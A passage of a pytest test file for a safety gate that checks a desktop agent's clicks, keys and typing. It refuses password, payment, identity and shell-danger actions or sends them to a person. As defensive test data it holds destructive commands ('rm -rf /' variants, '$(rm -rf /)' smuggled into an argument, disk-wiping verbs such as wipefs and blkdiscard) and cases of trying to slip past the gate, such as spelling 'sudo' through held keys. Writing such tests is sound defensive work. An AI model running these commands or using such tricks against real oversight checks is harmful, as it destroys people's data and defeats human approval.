    d = drive(f"click {centre(NEXT)}", f, mode=mode)
    assert d.statuses == ["done"] and d.rules == [g.ALLOWED]


def test_an_unknown_focus_or_an_unknown_role_fails_closed():
    nothing_focused = el(5, "push button", "Next", (400, 400, 80, 30))
    assert one("press space", nothing_focused).rule == "unknown-focus"
    odd = el(9, "widget", "Thing", (0, 0, 10, 10), focused=True)
    assert one("press space", odd).rule == "unknown-focus"
    page = el(9, "document web", "Page", (0, 0, 10, 10), focused=True)
    assert one("press space", page).rule == "unknown-focus"
    assert one('type #5 "a b"', NEXT).rule == "unknown-focus"           # typing a space into a button presses it


def test_a_pointer_press_off_the_mapped_frame_is_unknown():
    s = g.Situation((NEXT,), ev.Mapping.identity(W, H))
    line = g.Line(c.Click(at=c.Point(5000, 5000, "pixels")), s)
    assert line.press_sites() == [g.UNKNOWN]


# ========================================================== C3: what is under the point (F7) and the cookie banner
def test_every_element_under_the_point_is_judged_not_only_the_smallest():
    account = el(9, "push button", "Delete account", (100, 100, 200, 40))
    icon = el(10, "icon", "", (110, 110, 20, 20))
    v = one("click 120 120", account, icon)
    assert v.rule == "risky-target" and "Delete account" in v.reason


def test_an_unnamed_control_is_an_unknown_target_and_a_blank_spot_is_not():
    icon = el(10, "push button", "", (110, 110, 20, 20))
    assert one("click 120 120", icon).rule == "unknown-target"
    assert one("click 700 700", icon).outcome == g.ALLOWED                       # nothing there
    doc = el(11, "document", "notes.txt", (0, 0, 800, 600))
    assert one("click 400 300", doc).outcome == g.ALLOWED                        # a plain document area
    window = el(12, "frame", "Files", (0, 0, W, H))
    assert one("click 1000 700", window).outcome == g.ALLOWED                    # only the window


def test_a_cookie_accept_is_recognised_from_the_banners_own_text_in_a_browser_window():
    window = el(20, "document web", "News – Browser", (0, 0, W, H))
    banner = el(21, "section", "", (0, 600, W, 200))
    text = el(22, "label", "We use cookies to improve your experience.", (20, 620, 800, 30))
    ok = el(23, "push button", "OK", (1000, 640, 80, 30))
    reject = el(24, "push button", "Reject all", (1100, 640, 120, 30))
    assert one(f"click {centre(ok)}", window, banner, text, ok, reject).rule == "cookie"
    assert one(f"click {centre(reject)}", window, banner, text, ok, reject).outcome == g.ALLOWED
    # with no banner container, the text on the button's own row counts
    assert one(f"click {centre(ok)}", window, text, ok).rule == "cookie"
    # an OK in an ordinary dialog is ordinary
    dialog = el(25, "dialog", "Save changes?", (300, 300, 400, 200))
    ok2 = el(26, "push button", "OK", (500, 450, 80, 30))
    assert one(f"click {centre(ok2)}", window, dialog, ok2).outcome == g.ALLOWED


# ===================================================== C3: every line judged on the screen as it is just before it
PAY = el(30, "push button", "Pay now", (400, 400, 80, 30))
UNDER = (440, 415)                                           # the point under NEXT, then under what scrolls there


def _becomes(*elements: Element, focus: int | None = -1):
    def change(f: FakeBackend) -> None:
        f.drop(NEXT.id)
        f.put(*elements)
        if focus != -1:
            f.focus(focus)
    return change


@pytest.mark.parametrize("now,rule", [
    (dataclasses.replace(PASSWORD, rect=NEXT.rect), "password"),
    (el(31, "check box", "I'm not a robot", NEXT.rect), "captcha"),
    (dataclasses.replace(PAY, rect=NEXT.rect), "payment-identity"),
    (el(32, "push button", "Accept all cookies", NEXT.rect), "cookie"),
])
def test_a_scroll_that_brings_something_under_the_point_is_seen_by_the_next_line(now, rule):
    f = fake(NEXT, MESSAGE).then("post", _becomes(now))
    d = drive(f"scroll {UNDER[0]} {UNDER[1]} 0 300\nclick {UNDER[0]} {UNDER[1]}", f)
    assert d.rules == [g.ALLOWED, rule] and d.statuses[0] == "done" and d.statuses[1] == "refused"
    assert not any(isinstance(e, ev.MouseDown) for e in f.posted)                 # the click never went out
    # without the scroll's change, the same click on Next runs
    d = drive(f"scroll {UNDER[0]} {UNDER[1]} 0 300\nclick {UNDER[0]} {UNDER[1]}", fake(NEXT, MESSAGE))
    assert d.statuses == ["done", "done"]


@pytest.mark.parametrize("field,rule", [(PASSWORD, "password"), (CARD, "payment-identity")])
def test_a_tab_that_moves_to_a_password_or_card_field_is_seen_by_the_next_line(field, rule):
    name = el(6, "entry", "Name", (100, 500, 200, 30), focused=True)
    f = fake(name, field).then("post", lambda x: x.focus(field.id))
    d = drive('press tab\ntype "4111 1111"', f)
    assert d.rules == [g.ALLOWED, rule] and d.statuses == ["done", "refused"]


def test_an_open_or_a_wait_that_loads_a_checkout_is_seen_by_the_next_line():
    cont = el(5, "push button", "Continue", (400, 400, 80, 30))
    f = fake(cont).then("open", lambda x: x.put(CARD))
    d = drive(f'open "https://shop.example"\nclick {centre(cont)}', f, mode="auto")
    assert d.rules == [g.ALLOWED, "payment-identity"] and d.asked and d.statuses == ["done", "refused"]
    f = fake(cont)
    d = drive(f"wait 500\nclick {centre(cont)}", f, sleep=lambda s: f.put(CARD))
    assert d.rules == [g.ALLOWED, "payment-identity"] and d.statuses == ["done", "refused"]


def test_a_right_click_that_opens_a_menu_is_seen_by_the_next_line():
    item = el(40, "menu item", "Delete permanently", (420, 420, 160, 24))
    f = fake(NEXT).then("post", lambda x: x.put(item))
    d = drive(f"click {centre(NEXT)} right\nclick {centre(item)}", f, mode="ask")
    assert d.rules == [g.ALLOWED, "risky-target"] and d.asked and d.statuses == ["done", "refused"]


def test_space_that_opens_a_dialog_is_seen_by_the_next_line():
    ok = el(41, "push button", "OK", (400, 400, 80, 30), focused=True)
    delete = el(42, "push button", "Delete", (500, 500, 80, 30), focused=True)
    f = fake(ok).then("post", lambda x: x.put(dataclasses.replace(ok, focused=False), delete))
    d = drive("press space\npress enter", f, mode="ask")
    assert d.rules == [g.ALLOWED, "risky-target"] and d.statuses == ["done", "refused"]


def test_a_chord_that_opens_a_new_tab_or_a_terminal_is_seen_by_the_next_line():
    bar = el(50, "entry", "Address and search bar", (0, 0, 800, 30))
    login = dataclasses.replace(PASSWORD, focused=True)
    f = fake(bar).then("post", lambda x: x.put(login))
    d = drive('press ctrl+t\ntype "hunter2"', f)
    assert d.rules == [g.ALLOWED, "password"]
    f = fake(bar).then("post", lambda x: x.put(TERM))
    d = drive('press ctrl+alt+t\ntype "sudo ls"', f)
    assert d.rules == [g.ALLOWED, "shell-danger"]


def test_the_table_is_read_before_every_line_but_after_ones_that_post_no_input():
    f = fake(NEXT, MESSAGE)
    drive(f"move 10 10\ninspect 0 0 100 100\nclick {centre(NEXT)}\nscroll 5 5 0 10\nwait 10", f)
    # one read for move (reused by inspect), then one before the click (a move may open a menu), one before the
    # scroll and one before the wait
    assert f.calls.count("elements") == 4
    assert {c.Inspect, c.PointAt, c.Copy, c.Note, c.Done} == set(REUSES_TABLE)


def test_a_hover_that_opens_a_menu_is_seen_by_the_press_that_follows():
    """N1: `move` posts input: a hover menu it opens is read before the click, and a drag made of lines too."""
    pay = dataclasses.replace(PAY, id=33, name="Pay $999", rect=(420, 400, 120, 30))
    f = fake(NEXT).then("post", lambda x: x.put(pay))
    d = drive(f"move {UNDER[0]} {UNDER[1]}\nclick {UNDER[0]} {UNDER[1]}", f, mode="auto")
    assert d.rules == [g.ALLOWED, "payment-identity"] and d.asked and d.statuses == ["done", "refused"]
    assert not any(isinstance(e, ev.MouseDown) for e in f.posted)
    f = fake(NEXT).then("post", lambda x: x.put(pay), after=1)
    d = drive(f"move 10 10\nhold mouse\nmove {UNDER[0]} {UNDER[1]}\nrelease mouse", f, mode="auto")
    assert d.rules[-1] == "payment-identity" and d.statuses[-1] == "refused" and d.asked


def test_a_refusal_stops_the_turn_there_and_nothing_later_is_asked():
    d = drive(f'move 10 10\ntype "sudo ls"\nclick {centre(SEND)}', fake(SEND, TERM), mode="ask", yes=True)
    assert d.statuses == ["done", "refused", "skipped"] and not d.asked
    assert len(d.result.rulings) == 2


def test_typed_text_never_reaches_a_verdict_a_summary_or_a_hint():
    secret = "correct-horse-battery"
    for line in (f'type "sudo {secret}"', f'type "{secret}\\n"', f'type #4 "{secret}"', f'type "{secret} x"'):
        d = drive(line, fake(MESSAGE, PASSWORD, TERM), mode="ask")
        blob = json.dumps(d.result.records) + repr([r.verdict.action for r in d.result.rulings]) + d.result.text()
        assert secret not in blob and all(secret not in x[1] for x in d.denials) and all(
            secret not in a for a in d.asked), line


# ======================================================================== C3: each class under each approval mode
PAY_NOW = el(9, "push button", "Pay now", (10, 10, 80, 30))
PASSPORT = el(9, "push button", "Upload passport", (10, 10, 80, 30))
CASES = {
    "allowed": ("move 10 10", (MESSAGE,), {}),
    "denied": ('type "sudo ls"', (TERM,), {}),
    "irreversible": (f"click {centre(SEND)}", (SEND, MESSAGE), {}),
    "payment": (f"click {centre(PAY_NOW)}", (PAY_NOW,), {}),
    "identity": (f"click {centre(PASSPORT)}", (PASSPORT,), {}),
    "unchecked-command": ("press enter", (el(5, "push button", "Next", (400, 400, 80, 30)),), {}),
}
# (class, mode) → (runs, how, gate); "person": the person decides
EXPECTED = {
    ("allowed", "auto"): (True, "not needed", None), ("allowed", "ask"): (True, "not needed", None),
    ("allowed", "deny"): (True, "not needed", None),
    ("denied", "auto"): (False, None, "shell-danger"), ("denied", "ask"): (False, None, "shell-danger"),
    ("denied", "deny"): (False, None, "shell-danger"),
    ("irreversible", "auto"): (True, "auto", None), ("irreversible", "ask"): ("person", "human", "approval-person"),
    ("irreversible", "deny"): (False, None, "approval-deny-mode"),
    ("payment", "auto"): ("person", "human", "approval-payment"),
    ("payment", "ask"): ("person", "human", "approval-payment"),
    ("payment", "deny"): (False, None, "approval-deny-mode"),
    ("identity", "auto"): ("person", "human", "approval-identity"),
    ("identity", "ask"): ("person", "human", "approval-identity"),
    ("identity", "deny"): (False, None, "approval-deny-mode"),
    ("unchecked-command", "auto"): ("person", "human", "approval-person"),
    ("unchecked-command", "ask"): ("person", "human", "approval-person"),
    ("unchecked-command", "deny"): (False, None, "approval-deny-mode"),
}


@pytest.mark.parametrize("kind,mode", list(EXPECTED))
@pytest.mark.parametrize("yes", [True, False])
def test_each_class_under_each_approval_mode(kind, mode, yes):
    line, elements, kw = CASES[kind]
    asked: list[str] = []
    denials: list[tuple] = []

    def ask(summary: str) -> bool:
        asked.append(summary)
        return yes

    ruling = g.Gate().decide(turn(line, *elements)[0], situation(*elements, **kw), ApprovalPolicy(mode=mode),
                             ask_human=ask, on_denial=lambda gate, refused, url=None: denials.append((gate, refused)))
    runs, how, gate = EXPECTED[(kind, mode)]
    if runs == "person":
        assert len(asked) == 1
        runs, gate = yes, (None if yes else gate)
    else:
        assert not asked
    assert ruling.runs is runs
    if how:
        assert ruling.how.startswith(how)
    assert ruling.gate == gate
    assert [d[0] for d in denials] == ([gate] if gate else [])
    record = ruling.record()
    if kind not in ("allowed", "denied"):
        assert record["class"] == kind


def test_the_gate_never_weakens_the_approval_policy():
    """An approval verdict goes to ApprovalPolicy as it is: the gate adds no class but the one S4 defines and lets
    nothing past the policy (deny mode denies every approval, whatever the rule)."""
    for kind in ("irreversible", "payment", "identity", "unchecked-command"):
        line, elements, kw = CASES[kind]
        ruling = g.Gate().decide(turn(line, *elements)[0], situation(*elements, **kw), ApprovalPolicy(mode="deny"),
                                 ask_human=lambda s: True)
        assert not ruling.runs
    assert "unchecked-command" in [k.name for k in approvals.ACTION_CLASSES]


def test_the_new_gates_are_in_the_hints_table():
    assert "shell-danger" in hints.GATES
    assert all(r.gate in hints.GATES for r in g.GATE_RULES if r.gate)


def test_the_role_table_and_the_combo_table_are_well_formed():
    assert set(g.ROLE_KINDS.values()) <= {g.LINE, g.MESSAGE, g.DOCUMENT, g.SEARCH, g.TERMINAL, g.PASSWORD, g.CONTROL,
                                          g.CHECK, g.CONTAINER}
    for combo in g.COMBOS:
        assert combo.platforms and set(combo.platforms) <= set(keys.PLATFORMS)
        for k in combo.keys:
            assert keys.lookup(k).name == k


def test_the_window_title_is_shown_to_the_person_but_never_makes_a_payment():
    """S4 reads the target's own names, never the window title (as the browser tools never read a page's title):
    typing a name in a window called "Payments" commits nothing, nor typing in a document whose title holds a
    payment word; the person still sees the app when asked."""
    assert one('type #6 "Ada"', PLAIN, app="Payments - Bank").outcome == g.ALLOWED
    doc = el(9, "document", "Payment plan 2027.odt", (0, 0, 800, 600), focused=True)
    assert one('type "Rent is due on the first."', doc, app="Payment plan 2027.odt").outcome == g.ALLOWED
    asked = []
    ruling = g.Gate().decide(turn(f"click {centre(SEND)}", SEND)[0], situation(SEND, app="Mail"),
                             ApprovalPolicy(mode="ask"), ask_human=lambda s: asked.append(s) or True)
    assert ruling.runs and asked and asked[0].endswith(" in Mail")
    assert ruling.record()["app"] == "Mail"


# ============================================================================== C3: ordinary work never asks (F11)
def _b(i, name, role="push button", rect=None, **kw):
    return el(i, role, name, rect or (10 + (i % 10) * 120, 100 + (i // 10) * 40, 100, 30), **kw)


ADDRESS = el(60, "entry", "Address and search bar", (0, 0, 800, 30), focused=True)
FIND = el(61, "search field", "Find in page", (900, 0, 300, 30), focused=True)
BODY = el(62, "text", "Message body", (0, 200, 800, 400), focused=True)
SUBJECT = el(63, "entry", "Subject", (0, 150, 800, 30), focused=True)
DOC = el(64, "document text", "Payment plan.odt", (0, 50, 1280, 700), focused=True)
CODE = el(65, "code editor", "main.py", (0, 50, 1280, 700), focused=True)
NAME = el(66, "entry", "Folder name", (300, 300, 300, 30), focused=True)
SHELL = el(67, "terminal", "ada@box: ~/projects", (0, 0, 1280, 800), focused=True)


def _click(e):
    return (f"click {centre(e)}", (e,))


ORDINARY: dict[str, tuple[str, tuple[Element, ...]]] = {
    # the browser
    "back": _click(_b(1, "Back")), "forward": _click(_b(2, "Forward")), "reload": _click(_b(3, "Reload")),
    "home": _click(_b(4, "Home")), "a link": _click(_b(5, "Read more", "link")),
    "tab Posts": _click(_b(6, "Posts", "page tab")), "bookmark": _click(_b(7, "News", "push button")),
    "forgot password link": _click(_b(8, "Forgot password?", "link")),
    "forgot password button": _click(_b(9, "Forgot password?")),
    "show more": _click(_b(10, "Show more")),
    "an address": ('type "example.org\\n"', (ADDRESS,)), "a search": ('type "how does sudo work\\n"', (ADDRESS,)),
    "find in page": ('type "invoice"\npress enter', (FIND,)), "new tab": ("press ctrl+t", (ADDRESS,)),
    "address bar": ("press ctrl+l", (ADDRESS,)), "scroll": ("scroll 600 400 0 500", (DOC,)),
    "page down": ("press pagedown", (DOC,)), "escape": ("press escape", (ADDRESS,)),
    "reopen tab": ("press ctrl+shift+t", (ADDRESS,)), "zoom": ("press ctrl+=", (ADDRESS,)),
    # mail
    "folder Sent": _click(_b(11, "Sent", "tree item")), "folder Trash": _click(_b(12, "Trash", "tree item")),
    "folder Inbox": _click(_b(13, "Inbox", "tree item")), "reply": _click(_b(14, "Reply")),
    "mail forward": _click(_b(15, "Forward")), "compose": _click(_b(16, "Compose")),
    "archive": _click(_b(17, "Archive")), "mark read": _click(_b(18, "Mark as read")),
    "a body": ('type "Hello Ada, see you at 10."', (BODY,)), "a subject": ('type "Meeting notes"', (SUBJECT,)),
    "search mail": ('type "invoice 2026"\npress enter', (FIND,)),
    # files
    "open Documents": ("double 70 125", (_b(20, "Documents", "list item", (10, 110, 120, 30)),)),
    "new folder": _click(_b(21, "New Folder")), "folder name": ('type "reports"', (NAME,)),
    "copy": ("press ctrl+c", (NAME,)), "open Downloads": ('open "Downloads"', ()), "open Files": ('open "Files"', ()),
    "sort": _click(_b(22, "Sort by name")), "rename": _click(_b(23, "Rename")),
    # editors
    "a paragraph": ('type "First line.\\nSecond line."', (DOC,)), "Return in a document": ("press enter", (DOC,)),
    "code with a tab": ('type "def f():\\n\\treturn 1\\n"', (CODE,)), "Return in code": ("press enter", (CODE,)),
    "shell text in a document": ('type "then run rm -rf build and sudo make install"', (DOC,)),
    "menu Format": _click(_b(24, "Format", "menu")), "bold": _click(_b(25, "Bold", "menu item")),
    "save": ("press ctrl+s", (DOC,)), "undo": ("press ctrl+z", (DOC,)), "paste": ("press ctrl+v", (DOC,)),
    "insert table": _click(_b(26, "Insert table", "menu item")),
    # the terminal
    "ls": ('type "ls -la\\n"', (SHELL,)), "cd": ('type "cd ~/projects\\n"', (SHELL,)),
    "git status": ('type "git status\\n"', (SHELL,)), "pip install": ('type "pip install requests\\n"', (SHELL,)),
    "rm -rf build": ('type "rm -rf build\\n"', (SHELL,)), "pytest": ('type "python3 -m pytest -q\\n"', (SHELL,)),
    "ls then Return": ('type "ls"\npress enter', (SHELL,)), "cancel a line": ("press ctrl+c", (SHELL,)),
    "redirect": ('type "echo hello > out.txt\\n"', (SHELL,)),
    "mkdir": ('type "mkdir -p reports && cd reports\\n"', (SHELL,)),
    "git log": ('type "git log --oneline -5\\n"', (SHELL,)), "make": ('type "make test\\n"', (SHELL,)),
    # anywhere
    "an OK": _click(_b(27, "OK")), "look": ("move 10 10\nwait 300\ninspect 0 0 400 300", ()),
}
# What truly sends, deletes for good, pays or signs still asks (in ask mode; payment in every mode).
STILL_ASKS = {
    "send": _click(_b(1, "Send")), "delete permanently": _click(_b(2, "Delete permanently")),
    "empty trash": _click(_b(3, "Empty Trash")), "pay": _click(_b(4, "Pay now")), "sign": _click(_b(5, "Sign")),
    "Return in a message": ("press enter", (BODY,)), "close window": ("press ctrl+w", (DOC,)),
}


def test_about_sixty_ordinary_desktop_actions_run_without_a_question_in_auto_and_ask_mode():
    assert len(ORDINARY) >= 60
    wrong = []
    for mode in ("auto", "ask"):
        for name, (text, elements) in ORDINARY.items():
            d = drive(text, fake(*elements), mode=mode)
            if d.asked or any(s not in ("done", "no-input") for s in d.statuses):
                wrong.append(f"{mode} {name}: {d.statuses} {d.rules}")
    assert not wrong, "\n".join(wrong)


def test_what_truly_sends_deletes_pays_or_signs_still_asks():
    for name, (text, elements) in STILL_ASKS.items():
        d = drive(text, fake(*elements), mode="ask")
        assert d.asked and d.statuses[-1] == "refused", name


# ================================================================ C3: the second review's findings (N1–N22, 2026-12-22)
def test_a_line_the_person_approved_is_judged_again_and_refused_when_the_screen_changed():
    """N2: the person approves a click on Send; meanwhile a password field takes its place: the click never goes
    out, and the person is not asked again."""
    f = fake(SEND, MESSAGE)
    swapped = dataclasses.replace(PASSWORD, rect=SEND.rect)

    def ask(summary: str) -> bool:
        f.drop(SEND.id)
        f.put(swapped)
        asked.append(summary)
        return True

    asked: list[str] = []
    d = Driver(f, ApprovalPolicy("ask"), ask_human=ask, sleep=lambda s: None)
    t = c.parse(f"click {centre(SEND)}", coords="pixels", size=(W, H), elements=table(SEND, MESSAGE))
    r = d.run(t.runnable, f.frame.mapping)
    assert [x.status for x in r.turn.lines] == ["refused"] and len(asked) == 1
    assert "the screen changed while waiting for the approval" in r.turn.lines[0].detail
    assert not any(isinstance(e, ev.MouseDown) for e in f.posted)
    # the same answer on a fresh read: it runs
    f = fake(SEND, MESSAGE)
    d = drive(f"click {centre(SEND)}", f, mode="ask", yes=True)
    assert d.statuses == ["done"] and len(d.asked) == 1


def test_a_focus_that_moved_while_waiting_refuses_the_approved_line():
    body = dataclasses.replace(BODY)
    f = fake(body, dataclasses.replace(SUBJECT, focused=False))
    asked: list[str] = []

    def ask(summary: str) -> bool:
        asked.append(summary)
        f.focus(SUBJECT.id)
        return True

    d = Driver(f, ApprovalPolicy("ask"), ask_human=ask, sleep=lambda s: None)
    r = d.run(turn("press enter", body), f.frame.mapping)
    assert [x.status for x in r.turn.lines] == ["refused"] and len(asked) == 1
    assert not any(isinstance(e, ev.KeyDown) and e.key == "enter" for e in f.posted)


def test_the_pointer_is_forgotten_between_turns_and_a_button_needs_a_move_first():
    """N3: turn 1 holds at A and moves to B; letting go moves back to A. Turn 2's `hold mouse` is not judged at B
    (or anywhere): it is refused until the pointer is moved in that turn."""
    a, b = centre(NEXT), centre(SEND)
    f = fake(NEXT, SEND)
    driver = Driver(f, ApprovalPolicy("auto"), sleep=lambda s: None)
    drive(f"move {a}\nhold mouse\nmove {b}", f, driver=driver)
    assert driver.executor.held.pointer is None and driver.executor.held.empty
    d = drive("hold mouse", f, driver=driver)
    assert d.statuses == ["refused"] and d.rules == ["no-pointer"] and "move first" in d.last.how
    d = drive("release mouse", f, driver=driver)
    assert d.rules == ["no-pointer"]
    d = drive(f"move {a}\nhold mouse\nrelease mouse", f, driver=driver)
    assert d.statuses == ["done", "done", "done"]


def test_letting_go_records_the_move_back():
    f = fake(NEXT)
    x = Executor(f, sleep=lambda s: None)
    t = c.parse("move 10 10\nhold mouse\nmove 500 500", coords="pixels", size=(W, H), elements={})
    x.run(t.runnable, f.frame.mapping, before=lambda cmd: None)
    moves = [e for e in f.posted if isinstance(e, ev.MouseMove)]
    assert (moves[-1].x, moves[-1].y) == (moves[0].x, moves[0].y)      # moved back before the button went up
    assert x.held.pointer is None                            # and forgotten at the end of the turn


class _Recording(g.Gate):
    def __init__(self, fail_judge_on: int | None = None):
        super().__init__()
        self.ran_with: list = []
        self.judged = 0
        self.fail_judge_on = fail_judge_on

    def judge(self, cmd, situation, held=None):
        self.judged += 1
        if self.judged == self.fail_judge_on:
            raise RuntimeError("judge broke")
        return super().judge(cmd, situation, held)

    def ran(self, cmd, situation, held=None, *, ok=True):
        assert situation is not None
        self.ran_with.append(cmd.line)
        super().ran(cmd, situation, held, ok=ok)


@pytest.mark.parametrize("where", ["facts", "judge", "ask"])
@pytest.mark.parametrize("on_line", [1, 2])
def test_an_error_before_a_line_fails_it_lets_go_and_never_counts_it_as_run(where, on_line):
    """N4: an error in the facts, the judge or the approval callback fails that line, lets go of what earlier lines
    hold, and never reaches `gate.ran`."""
    f = fake(SEND, MESSAGE)
    calls = {"facts": 0}

    def facts():
        calls["facts"] += 1
        if where == "facts" and calls["facts"] == on_line:
            raise RuntimeError("facts broke")
        return g.Facts()

    def ask(summary: str) -> bool:
        if where == "ask":
            raise RuntimeError("the person's terminal broke")
        return True

    gate = _Recording(fail_judge_on=on_line if where == "judge" else None)
    d = Driver(f, ApprovalPolicy("ask"), gate=gate, facts=facts, ask_human=ask, sleep=lambda s: None)
    line = f"click {centre(SEND)}" if where == "ask" else "press a"
    text = line if on_line == 1 else f"hold shift\n{line}"
    t = c.parse(text, coords="pixels", size=(W, H), elements=table(SEND, MESSAGE))
    r = d.run(t.runnable, f.frame.mapping)
    assert r.turn.lines[on_line - 1].status == "failed"
    assert gate.ran_with == list(range(1, on_line))
    assert f.state.empty and not d.executor.held.keys            # shift was let go
    if on_line == 2:
        assert r.turn.released == ["shift"]


def test_keys_are_let_go_through_the_driver_on_stop_and_on_timeout():
    f = fake(SEND, MESSAGE)
    d = Driver(f, ApprovalPolicy("ask"), sleep=lambda s: None,
               ask_human=lambda s: d.executor.stop.set() or True)
    t = c.parse(f"hold shift\nclick {centre(SEND)}", coords="pixels", size=(W, H), elements=table(SEND, MESSAGE))
    r = d.run(t.runnable, f.frame.mapping)
    assert [x.status for x in r.turn.lines] == ["done", "stopped"] and r.turn.released == ["shift"] and f.state.empty
    now = [0.0]
    f = fake(MESSAGE)

    reads = iter([0.0, 100.0])

    def facts():
        now[0] += next(reads)                 # the second line's read took longer than the turn has
        return g.Facts()

    x = Executor(f, clock=lambda: now[0], sleep=lambda s: None)
    d = Driver(f, ApprovalPolicy("auto"), executor=x, facts=facts)
    t = c.parse('hold shift\ntype "a"', coords="pixels", size=(W, H), elements=table(MESSAGE))
    r = d.run(t.runnable, f.frame.mapping)
    assert r.turn.lines[-1].status == "timeout" and r.turn.released == ["shift"] and f.state.empty


def test_waiting_for_the_person_does_not_count_against_the_turns_time_limit():
    """N13: the person took longer than the turn's 60 s to answer; the approved click still runs."""
    now = [0.0]
    f = fake(SEND, MESSAGE)
    x = Executor(f, clock=lambda: now[0], sleep=lambda s: None)

    def ask(summary: str) -> bool:
        now[0] += 600.0
        return True

    d = Driver(f, ApprovalPolicy("ask"), executor=x, ask_human=ask)
    t = c.parse(f"click {centre(SEND)}\nwait 100", coords="pixels", size=(W, H), elements=table(SEND, MESSAGE))
    r = d.run(t.runnable, f.frame.mapping)
    assert [x.status for x in r.turn.lines] == ["done", "done"]


def test_the_executor_reads_held_keys_for_press_too():
    """N6: shift held by one line and insert pressed by the next paste into a focused password field."""
    f = fake(FOCUSED_PW)
    denied = []
    t = c.parse("hold shift\npress insert", coords="pixels", size=(W, H), elements={})
    r = Executor(f, on_denial=lambda gate, refused: denied.append(gate)).run(t.runnable, f.frame.mapping)
    assert [x.status for x in r.lines] == ["done", "refused"] and denied == ["password"]
    assert not any(isinstance(e, ev.KeyDown) and e.key == "insert" for e in f.posted)


def test_a_crop_is_judged_on_the_pixels_the_click_lands_on():
    """N18: a click found on an `inspect` crop is judged on the capture's pixels, where the click lands."""
    from scout.computer import capture as cap
    from scout.computer.driver import mappings
    pw = Element(2, "password text", "Password", rect=(800, 400, 300, 60), password=True)
    f = FakeBackend(1280, 800, elements=[pw])
    c5 = cap.Capturer(f, cap.CaptureSettings(quiet_ms=0, settle_ms=0), clock=lambda: 0.0, sleep=lambda s: None)
    shot = c5.frame()
    crop = c5.inspect(c.Rect(700, 300, 500, 300, "pixels"))
    m, source = mappings(crop)
    assert m is crop.mapping and source == shot.capture
    cx, cy = crop.mapping.to_shot(950, 430)                       # the password field's middle, on the crop
    t = c.parse(f"click {int(cx)} {int(cy)}", coords="pixels", size=(crop.width, crop.height), elements={})
    r = Driver(f, ApprovalPolicy("auto"), sleep=lambda s: None).run(t.runnable, crop)
    assert r.rulings[0].verdict.rule == "password" and not any(isinstance(e, ev.MouseDown) for e in f.posted)
    with pytest.raises(TypeError):
        mappings(object())


def test_a_password_field_whose_name_also_holds_a_harmless_phrase_is_one():
    """N7: the harmless phrase is taken out first, then the rest is read."""
    named = el(8, "entry", "Password (see password requirements)", (10, 10, 300, 30), focused=True)
    assert one('type "x"', named).rule == "password"
    assert one('type #8 "x"', named).rule == "password"
    assert g.says_password(el(9, "entry", "Contraseña", focused=True))
    assert not g.says_password(el(9, "entry", "Password requirements", focused=True))


@pytest.mark.parametrize("name", ["Show password", "Reveal password", "show the password"])
def test_pressing_show_password_is_refused_by_the_password_gate(name):
    """N15: it would put the password on the screen the model sees."""
    b = el(9, "push button", name, (10, 10, 120, 20))
    for line in (f"click {centre(b)}", "press #9"):
        v = one(line, b)
        assert (v.outcome, v.rule, v.gate) == (g.DENIED, "password", "password"), line
    assert one("press space", dataclasses.replace(b, focused=True)).rule == "password"
    for harmless in ("Hide password", "Forgot password?", "Password rules"):
        h = el(9, "push button", harmless, (10, 10, 120, 20))
        assert one(f"click {centre(h)}", h).outcome == g.ALLOWED, harmless


def test_a_text_field_named_password_counts_on_the_screen_and_under_a_press():
    named = el(8, "entry", "Password", (100, 400, 200, 30))
    assert one(f"click {centre(named)}", named).rule == "password"
    assert one('type "x"', named, NEXT).rule == "password"          # unknown focus, a password field on screen
    assert one('type "x"', NEXT, el(9, "push button", "Password help", (0, 0, 9, 9))).rule != "password"


def test_typing_under_a_held_key_still_counts_as_entering_text():
    """N15: `hold ctrl` then `type "x"` with an unknown focus and a password field on screen is refused."""
    v = g.Gate().judge(turn('type "x"')[0], situation(PASSWORD, NEXT), ev.Held(keys=["ctrl"]))
    assert v.rule == "password"


def test_every_line_a_return_runs_is_checked_not_only_the_first():
    """N8: `type "ls\\nsud\\t\\n"` on a person's own desktop: the second line is completed and unknown."""
    d = drive('type "ls\\nsud\\t\\n"', term_fake(), mode="auto")
    assert d.rules == ["unchecked-command"] and d.asked
    lines, rest = g.walk(g.TypedLine(), "ls\nsud\t\nab")
    assert [(t.text, t.known) for t in lines] == [("ls", True), ("sud\t", False)] and rest == g.TypedLine("ab")
    lines, rest = g.walk(g.TypedLine("ls \\"), "\n-la\n")
    assert [(t.text, t.known) for t in lines] == [("ls \\\n-la", True)] and rest == g.TypedLine()
    assert g.TypedLine().after("x" * (g.TYPED_LINE_CAP + 5)).known is False


@pytest.mark.parametrize("text", ['hold o', 'hold space', 'hold enter', 'press shift+\\', 'press shift+1',
                                  'hold shift\npress 7'])
def test_keys_the_typed_line_cannot_follow_are_refused_in_a_terminal(text):
    """N9: `type "sud"`, `hold o`, `release o`, `type " ls\\n"` spells sudo unseen; shift with a symbol is a pipe."""
    d = drive(f'type "sud"\n{text}', term_fake(), mode="auto")
    assert d.rules[-1] == "shell-keys" and d.statuses[-1] == "refused" and not d.denials
    assert "use type" in d.last.how


def test_shift_held_reads_with_a_letter_and_keys_stay_free_outside_a_terminal():
    d = drive('type "sud"\nhold shift\npress o', term_fake())
    assert d.rules[-1] == "shell-danger"                         # shift + o is O: SUDO
    assert one("hold a", MESSAGE).outcome == g.ALLOWED
    assert one("press shift+1", MESSAGE).outcome == g.ALLOWED


@pytest.mark.parametrize("text", [
    "rm -- x $(rm -rf /)", "chmod -- 644 f $(chmod -R 000 /)", "rm -rf /Users/ada/Documents", "rm -rf /Users/ada/*",
    "rm -rf /usr/*", "rm -rf /tmp/..", "rm -rf ~ada", "echo `rm -rf /`", "(rm -rf ~)", "{ rm -rf /; }",
    "rm -rf /home/ada/../..", "rm -r ~ada/Pictures",
])
def test_rm_and_chmod_are_read_in_every_command_with_paths_normalised(text):
    """N10."""
    assert g.shell_danger(text) is not None, text


@pytest.mark.parametrize("text", ["rm -rf build", "rm -rf ./node_modules", "rm -rf /tmp/x/y", "rm -r ~/src/app/build",
                                  "rm -rf /Users/ada/src/app/dist", "rm notes.txt", "chmod -R 755 ./site"])
def test_ordinary_rm_and_chmod_stay_allowed(text):
    assert g.shell_danger(text) is None, text


@pytest.mark.parametrize("text", ["diskutil zeroDisk disk2", "diskutil partitionDisk disk2 1 GPT", "wipefs -a /dev/sdb",
                                  "diskutil secureErase 0 disk2", "diskutil apfs deleteContainer disk3",
                                  "blkdiscard /dev/nvme0n1", "diskutil eraseDisk APFS X disk2"])
def test_every_disk_destroying_verb_is_denied(text):
    assert g.shell_danger(text) is not None, text
    assert g.shell_danger("diskutil list") is None


DESTRUCTIVE_LINES = {
